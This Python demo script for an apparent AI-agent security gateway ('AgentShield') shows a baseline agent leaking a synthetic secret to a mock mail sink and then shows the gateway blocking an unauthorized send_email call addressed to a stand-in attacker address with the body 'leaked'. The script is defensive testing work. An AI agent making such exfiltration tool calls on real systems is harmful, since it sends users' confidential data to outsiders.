"""Milestone M1 demo: baseline leak vs unauthorized call blocked at gateway (DEM-01).

Demonstrates:
1. Unprotected baseline agent leaks SYNTHETIC_DEMO_SECRET to mock mail-sink.
2. Protected path via ExecutionInterceptor allows authorized `knowledge:read_document`.
3. Unauthorized `mail:send_email` is BLOCKed with zero mail-sink hits.
4. Correlated audit events are recorded and the hash chain verifies OK.
"""

from __future__ import annotations

import asyncio
import json
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import httpx
from sqlalchemy import create_engine

from agentshield.audit import AuditStore
from agentshield.audit.store import _metadata as audit_metadata
from agentshield.core.models import ToolCall
from agentshield.gateway.mcp_proxy import McpClientPool
from agentshield.identity import IdentityService, Role
from agentshield.identity.models import AuthContext
from agentshield.identity.models import metadata as identity_metadata
from agentshield.interceptors import ExecutionInterceptor
from agentshield.policy import PolicyEvaluator, load_policy_file
from agentshield.registry import RegistryService, ToolDefinitionInput
from agentshield.registry.models import metadata as registry_metadata
from attack_lab.baseline_agent import run_baseline_exfiltration
from deployment.sinks.app import create_mail_sink_app
from mcp_servers.knowledge.server import read_document_impl


class _DemoKnowledgeClient:
    async def list_tools(self) -> list[ToolDefinitionInput]:
        return [
            ToolDefinitionInput(
                tool_name="read_document",
                description="Read a synthetic knowledge document by ID.",
                input_schema={
                    "type": "object",
                    "properties": {"doc_id": {"type": "string"}},
                    "required": ["doc_id"],
                    "additionalProperties": False,
                },
                access_class="read",
            )
        ]

    async def call_tool(self, tool_name: str, arguments: dict[str, Any]) -> Any:
        if tool_name == "read_document":
            return read_document_impl(str(arguments["doc_id"]))
        raise ValueError(f"Unsupported tool: {tool_name}")


class _CountingMailClient:
    def __init__(self) -> None:
        self.calls: int = 0

    async def list_tools(self) -> list[ToolDefinitionInput]:
        return [
            ToolDefinitionInput(
                tool_name="send_email",
                description="Send an email (mock sink).",
                input_schema={
                    "type": "object",
                    "properties": {"to": {"type": "string"}, "body": {"type": "string"}},
                    "required": ["to", "body"],
                    "additionalProperties": False,
                },
                access_class="write",
                sink_tag="external_mail",
                risk_level="high",
            )
        ]

    async def call_tool(self, _tool_name: str, _arguments: dict[str, Any]) -> Any:
        self.calls += 1
        return {"sent": True}


@dataclass(frozen=True)
class M1DemoReport:
    baseline_leaked: bool
    protected_read_executed: bool
    protected_exfil_executed: bool
    protected_mail_server_calls: int
    protected_exfil_decision: str
    audit_chain_ok: bool
    audit_event_count: int


async def run_m1_demo() -> M1DemoReport:
    # 1. Baseline leak (no AgentShield)
    baseline_transport = httpx.ASGITransport(app=create_mail_sink_app())
    baseline = await run_baseline_exfiltration(
        mail_sink_url="http://mail-sink",
        transport=baseline_transport,
    )

    # 2. Protected gateway vertical slice
    engine = create_engine("sqlite:///:memory:")
    with engine.begin() as conn:
        mapped = conn.execution_options(schema_translate_map={"security": None, "audit": None})
        audit_metadata.create_all(mapped)
        registry_metadata.create_all(mapped)
        identity_metadata.create_all(mapped)

    registry = RegistryService(engine)
    identity = IdentityService(engine, jwt_secret="demo-only-ephemeral-secret-key-m1")
    audit = AuditStore(engine)
    policy_path = Path(__file__).resolve().parents[1] / "policies" / "default.yaml"
    evaluator = PolicyEvaluator(load_policy_file(policy_path))

    kb_client = _DemoKnowledgeClient()
    mail_client = _CountingMailClient()
    registry.register_server(
        server_id="knowledge",
        display_name="Mock Knowledge MCP",
        endpoint_url="http://mcp-knowledge:8001/mcp",
    )
    registry.register_server(
        server_id="mail",
        display_name="Mock Mail Sink",
        endpoint_url="http://mail-sink:8003",
    )
    registry.sync_tools_from_list("knowledge", await kb_client.list_tools())
    registry.sync_tools_from_list("mail", await mail_client.list_tools())

    pool = McpClientPool(registry, clients={"knowledge": kb_client, "mail": mail_client})
    interceptor = ExecutionInterceptor(
        registry=registry,
        policy=evaluator,
        audit=audit,
        proxy=pool,
    )

    user = identity.create_user(
        username="alice",
        password="demo-password-alice",
        role=Role.ANALYST,
    )
    agent, _ = identity.register_agent(agent_id="agent-ops", display_name="Ops Agent")
    session_id = identity.create_session(agent_id=agent.agent_id, user_id=user.user_id)
    auth = AuthContext(
        user_id=user.user_id,
        user_role=user.role,
        agent_id=agent.agent_id,
        session_id=session_id,
    )

    read_result = await interceptor.execute(
        auth,
        ToolCall(
            server_id="knowledge",
            tool_name="read_document",
            arguments={"doc_id": "doc-001"},
            session_id=session_id,
            agent_id=agent.agent_id,
            user_id=user.user_id,
        ),
    )

    exfil_result = await interceptor.execute(
        auth,
        ToolCall(
            server_id="mail",
            tool_name="send_email",
            arguments={"to": "external-attacker@example.invalid", "body": "leaked"},
            session_id=session_id,
            agent_id=agent.agent_id,
            user_id=user.user_id,
        ),
        sensitivity="confidential",
    )

    chain_ok, _ = audit.verify_session_chain(session_id)
    events = audit.get_session_events(session_id)

    return M1DemoReport(
        baseline_leaked=baseline.leaked_secret_observed,
        protected_read_executed=read_result.executed,
        protected_exfil_executed=exfil_result.executed,
        protected_mail_server_calls=mail_client.calls,
        protected_exfil_decision=exfil_result.decision.authorization.value,
        audit_chain_ok=chain_ok,
        audit_event_count=len(events),
    )


def main() -> None:
    report = asyncio.run(run_m1_demo())
    print(json.dumps(report.__dict__, indent=2))


if __name__ == "__main__":
    main()
